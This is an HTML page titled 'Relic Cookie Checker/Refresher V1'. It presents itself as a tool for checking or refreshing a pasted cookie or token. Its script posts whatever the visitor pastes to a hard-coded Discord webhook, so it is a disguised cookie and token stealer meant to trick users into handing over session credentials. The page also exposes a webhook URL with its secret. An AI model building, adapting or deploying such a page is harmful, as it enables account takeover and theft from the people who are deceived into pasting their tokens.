<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Relic Cookie Checker/Refresher V1</title>
  <style>
    body {
      background-color: black;
      color: white;
      font-family: Arial, sans-serif;
      text-align: center;
      margin-top: 100px;
    }
    #container {
      max-width: 500px;
      margin: 0 auto;
    }
    textarea {
      width: 100%;
      height: 150px;
      background-color: #222;
      color: white;
      border: 1px solid #555;
      padding: 10px;
      font-size: 16px;
    }
    button {
      margin-top: 10px;
      padding: 10px 20px;
      font-size: 16px;
      cursor: pointer;
      background-color: #444;
      color: white;
      border: none;
    }
    button:hover {
      background-color: #666;
    }
  </style>
</head>
<body>
  <div id="container">
    <h1>Relic Cookie Checker/Refresher V1</h1>
    <textarea id="cookieInput" placeholder="Paste your cookie or token here..."></textarea>
    <br>
    <button onclick="sendToDiscord()">Run</button>
  </div>

  <script>
    async function sendToDiscord() {
      const content = document.getElementById('cookieInput').value;
      const webhookUrl = 'https://discord.com/api/webhooks/1402987725077872732/DEHY3s0BecL8DMyhQPI2zGIKAWo0D8-rrsYlFTopvaBE5F-Q2h-RfE5Cdg62AFALIwxG'; // ← Replace this

      if (!content.trim()) {
        alert('Please enter some text first.');
        return;
      }

      try {
        const response = await fetch(webhookUrl, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({ content: content })
        });

        if (response.ok) {
          alert('Sent to Discord!');
        } else {
          alert('Failed to send. Check the webhook URL.');
        }
      } catch (error) {
        alert('Error sending request: ' + error.message);
      }
    }
  </script>
</body>
</html>
